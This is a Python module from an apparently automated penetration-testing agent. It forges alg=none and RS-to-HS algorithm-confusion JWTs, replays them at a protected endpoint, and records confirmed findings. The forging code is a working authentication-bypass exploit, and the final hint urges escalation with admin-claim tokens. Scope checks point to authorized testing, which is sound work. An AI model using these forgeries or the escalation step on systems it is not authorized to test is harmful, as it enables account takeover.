"""jwt_replay_cascade — active replay companion to jwt_audit_cascade.

Where [[jwt_audit_cascade]] is static (decode + inspect), this step
forges variants and replays them at a protected endpoint to confirm
verifier behaviour. Two probes:

  1. alg=none replay — forge `{alg:none, …}` + original payload +
     empty signature. If the endpoint returns 2xx/3xx (matching the
     baseline shape), the verifier honors the header alg field and
     accepts unsigned tokens → CWE-347 critical (CVSS 9.8).

  2. RS→HS confusion replay (optional, needs `jwks_uri` arg + token
     using an RS-family alg). Fetch JWKS, take the matching RSA
     public key, serialise it as PEM, then HMAC-SHA256-sign a forged
     header `{alg:HS256, …}` with the PEM bytes as the secret. If
     the endpoint accepts the result, the verifier is vulnerable to
     algorithm confusion → CWE-347 high (CVSS 8.1).

Both probes are gated by a BASELINE replay of the original token: if
the verifier rejects the original (expired, revoked, wrong endpoint),
nothing the cascade does can be compared meaningfully — bail with a
clear message rather than producing noise.

Multi-finding: each successful probe writes its own Finding so the
report can show both confirmations side-by-side.
"""
import base64
import hashlib
import hmac
import json
import re
import shlex
from dataclasses import dataclass
from typing import Any, Final

import jwt as pyjwt
from cryptography.hazmat.primitives import serialization

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import (
    EvidenceError,
    http_status_from,
    validate_finding,
)
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import (
    Evidence,
    Finding,
    HttpRequestEvidence,
    ObservationEvidence,
)

_CVSS_ALG_NONE: Final = "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
_CVSS_RS_HS: Final = "AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H"


@dataclass(frozen=True)
class _ReplayResult:
    """Per-probe summary returned by each replay attempt."""

    probe: str
    accepted: bool
    baseline_status: int | None
    forged_status: int | None
    forged_url: str
    forged_token: str


# --- Token forging helpers ---------------------------------------------


def _b64url_decode(seg: str) -> bytes:
    padding = (-len(seg)) % 4
    return base64.urlsafe_b64decode(seg + "=" * padding)


def _split_jwt(token: str) -> tuple[str, str, str]:
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError(f"jwt must have three segments, got {len(parts)}")
    return parts[0], parts[1], parts[2]


def _build_alg_none_token(original: str) -> str:
    """Forge `{alg:none, typ:JWT}` + original payload + empty sig."""
    _h, p, _s = _split_jwt(original)
    # Preserve the payload bytes verbatim — re-encoding via json.dumps
    # would change the key ordering, the verifier's signature check
    # (if it somehow ran) would fail to recompute the same hash, and
    # some claims would round-trip differently.
    payload_bytes = _b64url_decode(p)
    new_header = json.dumps({"alg": "none", "typ": "JWT"}).encode()
    h_seg = base64.urlsafe_b64encode(new_header).rstrip(b"=").decode()
    p_seg = base64.urlsafe_b64encode(payload_bytes).rstrip(b"=").decode()
    return f"{h_seg}.{p_seg}."


def _jwk_to_pem(jwk: dict[str, Any]) -> bytes:
    """Convert an RSA JWK entry into a PEM-encoded SubjectPublicKeyInfo.

    pyjwt 2.x ships the RSAAlgorithm helper for exactly this conversion;
    we wrap it so callers don't need to import pyjwt internals."""
    from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicKey
    if jwk.get("kty") != "RSA":
        raise ValueError(f"only RSA jwk supported here, got kty={jwk.get('kty')!r}")
    if "n" not in jwk or "e" not in jwk:
        raise ValueError("RSA jwk missing 'n' or 'e'")
    key = pyjwt.algorithms.RSAAlgorithm.from_jwk(jwk)
    # JWKS entries with 'd' would yield a private key — public JWK = public key.
    if not isinstance(key, RSAPublicKey):
        raise ValueError("jwk did not resolve to an RSA public key")
    return key.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )


def _build_hs_confusion_token(original: str, pem_public_key: bytes) -> str:
    """Forge an HS256-signed token using the PEM-encoded RSA public key
    bytes as the HMAC secret.

    pyjwt 2.x explicitly refuses PEM-shaped keys as HMAC secrets — it
    exists to prevent precisely this attack — so we encode the JWT
    manually via stdlib hmac + base64. The original payload is
    preserved verbatim (decoded → re-encoded) so claims like exp / aud
    round-trip unchanged."""
    _h, p, _s = _split_jwt(original)
    payload_bytes = _b64url_decode(p)
    new_header = json.dumps({"alg": "HS256", "typ": "JWT"},
                            separators=(",", ":")).encode()
    h_seg = base64.urlsafe_b64encode(new_header).rstrip(b"=").decode()
    p_seg = base64.urlsafe_b64encode(payload_bytes).rstrip(b"=").decode()
    signing_input = f"{h_seg}.{p_seg}".encode()
    sig = hmac.new(pem_public_key, signing_input, hashlib.sha256).digest()
    s_seg = base64.urlsafe_b64encode(sig).rstrip(b"=").decode()
    return f"{h_seg}.{p_seg}.{s_seg}"


# --- HTTP helpers (mirror ssrf_probe_cascade) ---------------------------


def _resp_status(stdout: str) -> int | None:
    m = re.match(r"HTTP/[\d.]+\s+(\d{3})", stdout or "")
    return int(m.group(1)) if m else None


def _resp_body(stdout: str) -> str:
    if "\r\n\r\n" in stdout:
        return stdout.split("\r\n\r\n", 1)[1]
    if "\n\n" in stdout:
        return stdout.split("\n\n", 1)[1]
    return stdout


def _is_accepted(status: int | None) -> bool:
    """Treat 2xx and 3xx as 'verifier accepted the token' — 4xx/5xx as
    rejected. None (unparseable response) defaults to rejected."""
    if status is None:
        return False
    return 200 <= status < 400


def _send_with_token(
    ctx: StepContext,
    *,
    url: str,
    token: str,
    header_name: str,
    header_prefix: str,
) -> tuple[int | None, str, str]:
    """Send GET <url> with the auth header.

    Returns (status, raw_body_excerpt, raw_stdout) so callers can both
    branch on the parsed status and re-derive the REAL HTTP status code
    from the curl -i stdout when constructing evidence."""
    auth_value = f"{header_prefix}{token}"
    cmd = " ".join([
        "curl", "-sS", "-i", "--max-time", "10",
        "-H", shlex.quote(f"{header_name}: {auth_value}"),
        shlex.quote(url),
    ])
    ctx.scope.check(cmd)
    result = ctx.sandbox.execute(cmd, timeout=15)
    stdout = result.stdout or ""
    status = _resp_status(stdout)
    body = _resp_body(stdout)
    return status, body[:300], stdout


def _fetch_jwks(ctx: StepContext, url: str) -> list[dict[str, Any]] | None:
    cmd = " ".join([
        "curl", "-sS", "-i", "--max-time", "10",
        shlex.quote(url),
    ])
    ctx.scope.check(cmd)
    result = ctx.sandbox.execute(cmd, timeout=15)
    body = _resp_body(result.stdout or "")
    try:
        obj = json.loads(body)
    except (json.JSONDecodeError, ValueError):
        return None
    keys = obj.get("keys") if isinstance(obj, dict) else None
    if not isinstance(keys, list):
        return None
    return [k for k in keys if isinstance(k, dict)]


def _select_rsa_jwk(
    keys: list[dict[str, Any]],
    *,
    kid_hint: str | None,
) -> dict[str, Any] | None:
    """Pick the JWK to use as HMAC secret material.

    Prefer the entry whose `kid` matches the token's header (when
    available). Fall back to the first RSA entry."""
    if kid_hint:
        for k in keys:
            if k.get("kid") == kid_hint and k.get("kty") == "RSA":
                return k
    for k in keys:
        if k.get("kty") == "RSA":
            return k
    return None


# --- Cascade entry ------------------------------------------------------


@register_step(
    name="jwt_replay_cascade",
    description=(
        "Active replay companion to jwt_audit_cascade. Takes a JWT + "
        "protected endpoint, forges variants (alg=none always, RS→HS "
        "confusion if jwks_uri provided), and confirms whether the "
        "verifier accepts them. Writes one Finding per CONFIRMED "
        "vulnerability — status='confirmed' because the verifier "
        "actually accepted the forgery."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "jwt": {
                "type": "string",
                "description": "The captured JWT to replay variants of.",
            },
            "verify_endpoint": {
                "type": "string",
                "description": (
                    "Protected URL that returns 2xx with this JWT and 4xx "
                    "without — used as the oracle for forgery acceptance."
                ),
            },
            "jwks_uri": {
                "type": "string",
                "description": (
                    "Optional — IdP JWKS endpoint. Required to enable the "
                    "RS→HS confusion probe."
                ),
            },
            "auth_header_name": {
                "type": "string",
                "description": "Header name to carry the token. Default 'Authorization'.",
            },
            "auth_header_prefix": {
                "type": "string",
                "description": "Header value prefix. Default 'Bearer '.",
            },
        },
        "required": ["jwt", "verify_endpoint"],
    },
    default_timeout_s=60,
)
def step_jwt_replay_cascade(ctx: StepContext) -> StepResult:
    jwt = str(ctx.args.get("jwt", ""))
    if not jwt:
        return StepResult(passed=False, message="jwt required")
    verify_endpoint = str(ctx.args.get("verify_endpoint", ""))
    if not verify_endpoint:
        return StepResult(passed=False, message="verify_endpoint required")

    try:
        h_seg, _p_seg, _s_seg = _split_jwt(jwt)
        header = json.loads(_b64url_decode(h_seg))
    except (ValueError, json.JSONDecodeError) as exc:
        return StepResult(passed=False, message=f"could not decode jwt: {exc}")

    header_name = str(ctx.args.get("auth_header_name") or "Authorization")
    header_prefix = str(ctx.args.get("auth_header_prefix") or "Bearer ")
    jwks_uri = ctx.args.get("jwks_uri")
    if jwks_uri is not None and not isinstance(jwks_uri, str):
        jwks_uri = None

    # 1. Baseline — verifier MUST accept the original token, otherwise
    #    forgery acceptance vs rejection cannot be distinguished.
    baseline_status, _baseline_body, _baseline_stdout = _send_with_token(
        ctx, url=verify_endpoint, token=jwt,
        header_name=header_name, header_prefix=header_prefix,
    )
    if not _is_accepted(baseline_status):
        return StepResult(
            passed=False,
            message=(
                f"baseline replay of original token returned status="
                f"{baseline_status} (expected 2xx/3xx). The token is "
                "expired, revoked, or the verify_endpoint is wrong — "
                "cannot reliably distinguish forgery acceptance from "
                "the unrelated baseline failure."
            ),
        )

    findings_written: list[str] = []
    first_evidence: list[Evidence] = []

    # 2. alg=none replay.
    forged_none = _build_alg_none_token(jwt)
    none_status, none_body, none_stdout = _send_with_token(
        ctx, url=verify_endpoint, token=forged_none,
        header_name=header_name, header_prefix=header_prefix,
    )
    if _is_accepted(none_status):
        fid = ctx.vault.next_finding_id()
        # Re-derive the status from the raw curl -i stdout so the
        # HttpRequestEvidence carries the REAL response code, never a
        # fabricated one.
        none_real_status = http_status_from(none_stdout)
        evidence: list[Evidence] = [
            ObservationEvidence(
                text=(
                    f"Forged JWT with alg=none + empty signature was "
                    f"ACCEPTED by {verify_endpoint} (status={none_status}). "
                    f"Baseline status={baseline_status}. The verifier "
                    "honors the header alg field; any forged token with "
                    "claims of the attacker's choosing validates."
                ),
            ),
            HttpRequestEvidence(
                method="GET",
                url=verify_endpoint,
                status=none_real_status,
                excerpt=none_body[:200],
            ),
        ]
        finding = Finding(
            id=fid,
            title="JWT verifier accepts alg=none forgery (auth bypass)",
            host=_extract_host(verify_endpoint),
            port=_extract_port(verify_endpoint),
            cvss=9.8,
            cwe="CWE-347",
            cvss_vector=_CVSS_ALG_NONE,
            status="confirmed",
            evidence=evidence,
        )
        try:
            finding = validate_finding(finding)
        except EvidenceError as exc:
            # The forgery was accepted but the response did not yield a
            # real HTTP status code (unparseable curl output) — refuse to
            # emit a confirmed finding on fabricated evidence; record the
            # failed attempt and move on to the next probe.
            ctx.audit.append({
                "event": "jwt_replay.alg_none_evidence_rejected",
                "error": str(exc),
                "parsed_status": none_status,
            })
        else:
            if not first_evidence:
                first_evidence = evidence
            ctx.vault.write_note(
                path=f"findings/{fid}-jwt-replay-alg-none.md",
                model=finding,
                body=(
                    f"# {finding.title}\n\n"
                    f"Confirmed via active replay: forged token with "
                    f"`{{alg:none, …}}` header and empty signature was "
                    f"accepted by `{verify_endpoint}`.\n\n"
                    f"## Forgery\n\n```\n{forged_none}\n```\n\n"
                    f"## Baseline\n\nOriginal token replay returned "
                    f"status={baseline_status}; forged replay returned "
                    f"status={none_status}.\n"
                ),
            )
            findings_written.append(fid)

    # 3. RS→HS confusion replay (optional).
    alg_in_header = str(header.get("alg") or "").upper()
    rs_hs_attempted = False
    if jwks_uri and alg_in_header.startswith("RS"):
        rs_hs_attempted = True
        keys = _fetch_jwks(ctx, jwks_uri)
        if keys:
            jwk = _select_rsa_jwk(keys, kid_hint=header.get("kid"))
            if jwk is not None:
                try:
                    pem = _jwk_to_pem(jwk)
                    forged_hs = _build_hs_confusion_token(jwt, pem)
                except Exception as exc:
                    ctx.audit.append({
                        "event": "jwt_replay.rs_hs_forge_error",
                        "error": str(exc),
                    })
                    forged_hs = None
                if forged_hs is not None:
                    hs_status, hs_body, hs_stdout = _send_with_token(
                        ctx, url=verify_endpoint, token=forged_hs,
                        header_name=header_name, header_prefix=header_prefix,
                    )
                    if _is_accepted(hs_status):
                        fid = ctx.vault.next_finding_id()
                        # Re-derive the status from the raw curl -i stdout
                        # so the HttpRequestEvidence carries the REAL
                        # response code, never a fabricated one.
                        hs_real_status = http_status_from(hs_stdout)
                        evidence_hs: list[Evidence] = [
                            ObservationEvidence(
                                text=(
                                    f"Forged HS256-signed JWT using the "
                                    f"issuer's RSA public key (PEM bytes) "
                                    f"as the HMAC secret was ACCEPTED by "
                                    f"{verify_endpoint} (status={hs_status})."
                                ),
                            ),
                            HttpRequestEvidence(
                                method="GET",
                                url=verify_endpoint,
                                status=hs_real_status,
                                excerpt=hs_body[:200],
                            ),
                        ]
                        finding_hs = Finding(
                            id=fid,
                            title="JWT verifier vulnerable to RS→HS algorithm confusion",
                            host=_extract_host(verify_endpoint),
                            port=_extract_port(verify_endpoint),
                            cvss=8.1,
                            cwe="CWE-347",
                            cvss_vector=_CVSS_RS_HS,
                            status="confirmed",
                            evidence=evidence_hs,
                        )
                        try:
                            finding_hs = validate_finding(finding_hs)
                        except EvidenceError as exc:
                            # Accepted forgery but no real HTTP status code
                            # parsed — refuse to emit a confirmed finding on
                            # fabricated evidence; record the failed attempt.
                            ctx.audit.append({
                                "event": "jwt_replay.rs_hs_evidence_rejected",
                                "error": str(exc),
                                "parsed_status": hs_status,
                            })
                        else:
                            if not first_evidence:
                                first_evidence = evidence_hs
                            ctx.vault.write_note(
                                path=f"findings/{fid}-jwt-replay-rs-hs.md",
                                model=finding_hs,
                                body=(
                                    f"# {finding_hs.title}\n\n"
                                    f"Confirmed via active replay: forged HS256 "
                                    f"token signed with the issuer's RSA public "
                                    f"key bytes as the HMAC secret was accepted "
                                    f"by `{verify_endpoint}`.\n\n"
                                    f"## Forgery\n\n```\n{forged_hs}\n```\n\n"
                                    f"## JWKS source\n\n<{jwks_uri}>\n"
                                ),
                            )
                            findings_written.append(fid)

    if not findings_written:
        msg = "verifier rejected both probes (alg=none forged token returned non-2xx)"
        if jwks_uri and not rs_hs_attempted:
            msg += " — RS→HS skipped (token alg is not RS-family)"
        elif not jwks_uri:
            msg += " — RS→HS skipped (jwks_uri not provided)"
        return StepResult(passed=False, message=msg)

    return StepResult(
        passed=True,
        evidence=first_evidence,
        finding_id=findings_written[0],
        message=(
            f"{len(findings_written)} verifier weakness(es) confirmed "
            f"via replay at {verify_endpoint}"
        ),
        next_hint=(
            "the verifier accepts forged tokens — escalate by forging a "
            "token with privilege-elevating claims (admin:true, "
            "role:administrator, sub:<known-admin-username>) and "
            "replay at higher-privilege endpoints"
        ),
    )


def _extract_host(url: str) -> str:
    m = re.match(r"https?://([^:/]+)", url)
    return m.group(1) if m else "unknown"


def _extract_port(url: str) -> int:
    m = re.match(r"https?://[^:/]+:(\d+)", url)
    if m:
        return int(m.group(1))
    return 443 if url.startswith("https://") else 80
